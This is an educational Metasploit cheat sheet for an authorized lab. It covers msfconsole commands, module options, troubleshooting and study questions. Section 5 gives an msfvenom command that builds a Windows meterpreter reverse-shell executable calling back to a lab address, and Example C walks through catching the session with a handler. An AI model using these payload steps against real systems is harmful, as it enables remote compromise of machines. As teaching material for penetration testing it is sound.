---
title: Metasploit Cheat Sheet
module: References and Resources
category: Cheat Sheets
resource_type: cheat-sheet
difficulty: Advanced
status: ACTIVE
last_verified: 2026-11-27
tags: [cheat-sheet, penetration-testing, metasploit, exploitation, lab-only]
url: https://docs.metasploit.com/
related_modules: ["08-Penetration-Testing", "05-Linux-and-Ethical-Hacking-Tools", "09-Digital-Forensics"]
---

# Metasploit Cheat Sheet

> [!info]+ Key idea
>
> Metasploit Framework is a platform for developing and running exploit code in authorized tests. It provides modules, payloads, and a session manager. Use it only in an isolated lab or with written permission.

## 1. Topic and purpose

Metasploit Framework is an open-source project maintained by Rapid7 with a large community. It packages security research into modules. A module is a small piece of code that performs one task. Modules include exploits, payloads, auxiliary scanners, post-exploitation scripts, and encoders.

The purpose of Metasploit is to make exploitation repeatable. Instead of writing a proof of concept by hand, a tester selects a module, sets its options, and runs it. The framework handles the network connection and the payload delivery. This helps students learn how vulnerabilities are used in practice.

Metasploit is also a learning tool for defence. Blue teams study its modules to understand what attackers do. Detection engineering often starts with a safe lab run of a known module. Every action in this cheat sheet assumes a lab you control.

> [!warning]+ Authorized use only
>
> Never run Metasploit against a system you do not own. Exploitation can crash services and change data. Use an isolated virtual network and a disposable virtual machine. Keep a written scope and a rollback plan.

## 2. Prerequisites

- A lab network with no route to production systems.
- A vulnerable virtual machine such as Metasploitable, a intentionally vulnerable Docker image, or a licensed training target.
- A 64-bit Linux, macOS, or Windows host with Metasploit installed.
- Basic knowledge of IP addresses, ports, TCP and UDP, and the command line.
- Understanding of the vulnerability being tested. Read the module description first.

## 3. Architecture and module flow

Metasploit has several interfaces. `msfconsole` is the main interactive console. `msfvenom` builds payload files. `msfdb` manages the database. The RPC interface supports automation.

```mermaid
flowchart TD
  A["msfconsole"] --> B["Search modules"]
  B --> C["Select module with use"]
  C --> D["Set options"]
  D --> E["Run check or exploit"]
  E --> F["Session opens"]
  F --> G["Post modules run on session"]
```

The diagram shows the common flow. You search for a module, select it, set options, and run it. A successful run opens a session. A session is a connection to the target. Post-exploitation modules can then act on that session.

## 4. Command and feature summary

| Command | Syntax | Purpose |
|---|---|---|
| Start console | `msfconsole` | Open the interactive console |
| Search modules | `search <term>` | Find modules by name or description |
| Select module | `use <module>` | Load a module into the console |
| Show options | `show options` | List settings for the current module |
| Set value | `set <NAME> <value>` | Assign an option |
| Check target | `check` | Test whether the target appears vulnerable |
| Run module | `run` or `exploit` | Execute the module |
| List sessions | `sessions -l` | Show active sessions |
| Enter session | `sessions -i <id>` | Interact with a session |
| Background session | `Ctrl+Z` | Return to the console |
| Module details | `info <module>` | Read the module description |
| Build payload | `msfvenom -p <payload> LHOST=<ip> LPORT=<port> -f <format> -o <file>` | Create a payload file |

## 5. Syntax and invocation

```bash
# Start the console and initialise the database on first use.
msfdb init
msfconsole

# Inside msfconsole:
# search smb
# use auxiliary/scanner/smb/smb_version
# set RHOSTS 192.168.56.10
# run
```

```bash
# Build a payload for a lab Windows virtual machine.
# Replace the address with your own lab host address.
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f exe -o /labs/lab-payload.exe
```

```text
Generic msfvenom form:
msfvenom -p PAYLOAD LHOST=LOCAL_IP LPORT=LOCAL_PORT -f FORMAT -o OUTPUT_FILE
```

The `-p` flag selects the payload. `LHOST` is the address of your lab machine. `LPORT` is the port your handler listens on. The `-f` flag chooses the output format. The `-o` flag names the output file. Payload names and options change between releases. Check `msfvenom --list payloads` on your installation. Treat any syntax you have not checked as `UNVERIFIED`.

## 6. Parameters and options explained

| Option | Example | Meaning |
|---|---|---|
| `RHOSTS` | `192.168.56.10` | Target address or network range |
| `RPORT` | `445` | Target port |
| `LHOST` | `192.168.56.1` | Address the target connects back to |
| `LPORT` | `4444` | Local listening port |
| `PAYLOAD` | `windows/meterpreter/reverse_tcp` | Code run after exploitation |
| `TARGET` | `0` | Operating system or version index |
| `VERBOSE` | `false` | Show extra detail |
| `THREADS` | `1` | Parallel workers for scanners |

A reverse payload makes the target connect back to you. A bind payload opens a port on the target. Reverse payloads usually work better through NAT. Set `LHOST` to an address the target can reach. A common lab mistake is using `127.0.0.1`, which points back at the target itself.

## 7. Practical examples in an authorized lab

### Example A: service version scan

1. Start `msfconsole`.
2. Run `search smb version`.
3. Run `use auxiliary/scanner/smb/smb_version`.
4. Run `set RHOSTS 192.168.56.10`.
5. Run `run`.
6. Read the reported version and operating system.

### Example B: check before exploit

1. Load an exploit module that supports `check`.
2. Set `RHOSTS` and `RPORT`.
3. Run `check`.
4. Read the result. The word `Vulnerable` means the module found an indicator. It is not proof.
5. Only exploit if the lab target is in scope.

### Example C: handle a lab payload

1. Start a handler with `use exploit/multi/handler`.
2. Set the payload to match the generated file.
3. Set `LHOST` and `LPORT`.
4. Run `run -j` to start the handler in the background.
5. Deliver the generated file only inside your own lab.
6. Run `sessions -l` to see the new session.
7. Run `sessions -i 1` to interact with it.

Do not deliver payloads to any system outside the lab. Do not use social engineering against real people.

## 8. Output format and interpretation

Auxiliary modules print a table or a list. A scanner shows one line per host. Exploit modules print status lines such as `Sending stage` or `Meterpreter session opened`. A session line includes an id, an address, and a platform.

`show options` prints a table with columns for name, current setting, required status, and description. A blank required value must be filled before the module can run. `show advanced` reveals extra settings. `show missing` lists only options you still need to set.

Errors appear in red text in the console. Read the first error line. Later lines are often consequences. The `msfconsole` log can be saved with `spool /labs/msf.log`. Spool files contain sensitive data. Delete them when the lab ends.

## 9. Common errors

| Error or symptom | Likely cause | Fix |
|---|---|---|
| `No such module` | Wrong module path | Use `search` to find the correct path |
| `RHOSTS is required` | Target not set | Run `set RHOSTS <lab-ip>` |
| `Connection refused` | Target port closed or host down | Check the lab machine and port |
| Handler does not receive connection | `LHOST` is wrong | Use the address the target can reach |
| `Exploit completed, but no session was created` | Payload mismatch or AV | Match payload and handler settings |
| `Operation timed out` | Network filtering | Check the lab network and firewall |
| Database error at start | Database not initialised | Run `msfdb init` |

## 10. Troubleshooting

Begin with the module options. Run `show options` and `show missing`. Fill every required value. Next check the target with a harmless scanner. If a scanner cannot reach the host, an exploit will not reach it either.

For handler problems, compare the payload name in `msfvenom` with the payload set in the handler. They must match exactly. Confirm `LHOST` and `LPORT` in both places. Check that no other process uses the listening port.

For session problems, list sessions and interact with the correct id. Use `background` to return to the console. If a session dies, read the last console message. Pattern matches and service restarts are common causes in labs.

## 11. Security considerations

- Work on an isolated virtual network with host-only networking.
- Take a snapshot of the lab machine before exploitation.
- Never connect the lab to a corporate or home production network.
- Keep the framework updated. Old modules may behave differently.
- Record the module path, options, timestamp, and result in your notes.
- Delete payload files and session logs after the exercise.
- Some modules write files to the target. Note that side effect in your report.

## 12. Limitations

Metasploit does not find vulnerabilities by itself. You must identify a likely weakness first. The `check` method only looks for indicators. Many modules target older software, so they fail on patched systems. Success in a lab does not prove a finding in a real engagement. False positives and service crashes happen. Treat every result as a hypothesis to verify.

## 13. A repeatable learning workflow

1. Write the lab scope and the target address.
2. Identify the service and its version with a scanner.
3. Search for a module that matches the version.
4. Read the module description and references.
5. Run `check` if the module supports it.
6. Set all required options and run the module.
7. Record the exact output and any session id.
8. Revert the virtual machine to its snapshot.

This order keeps the exercise safe and educational. The reading step matters most. A module without understanding teaches very little.

## 14. Key terms

An exploit is code that takes advantage of a vulnerability. A payload is code run on the target after exploitation. A handler is a listener that waits for a reverse connection. A session is an active connection to a target. An auxiliary module performs a task without exploitation. A post module runs after a session exists.

A vulnerability is a weakness in software or configuration. A patch is a fix for a vulnerability. An indicator is a sign that a system may be vulnerable. Isolated networking means a virtual network with no route to other networks. Use these terms when you write a lab report.

## 15. Study questions

Question: What is the difference between an exploit and a payload? Answer: An exploit takes advantage of a vulnerability. A payload is the code that runs after the exploit works. The same payload can be used with several exploits.

Question: Why set `LHOST` to a reachable address? Answer: A reverse payload connects back to that address. If you use loopback, the target connects to itself. The handler then receives nothing.

Question: What does the `check` command prove? Answer: It only reports an indicator. It does not prove that exploitation will work. Always read the module description and record the check result.

Question: Why take a virtual machine snapshot? Answer: Exploitation can change the target. A snapshot lets you restore the lab quickly. This keeps later exercises repeatable.

Question: When should you use an auxiliary module? Answer: Use one when you want to gather information without exploitation. Scanners are safer for learning because they change less state. Start with them before you run exploit modules.

## 16. Summary

Metasploit turns published research into repeatable lab exercises. The console gives every module the same interface, so learning one module teaches you the shape of the rest. Start with scanners, read descriptions, and use `check` before exploitation. Record the options you set and restore the lab afterwards. The framework is a way to study exploitation, not a replacement for understanding the vulnerability.

## References

- [Metasploit Framework Documentation](https://docs.metasploit.com/) — Rapid7 and the Metasploit project. Accessed 2026-11-27.

Related vault paths: `08-Penetration-Testing/`, `05-Linux-and-Ethical-Hacking-Tools/`, `09-Digital-Forensics/`.
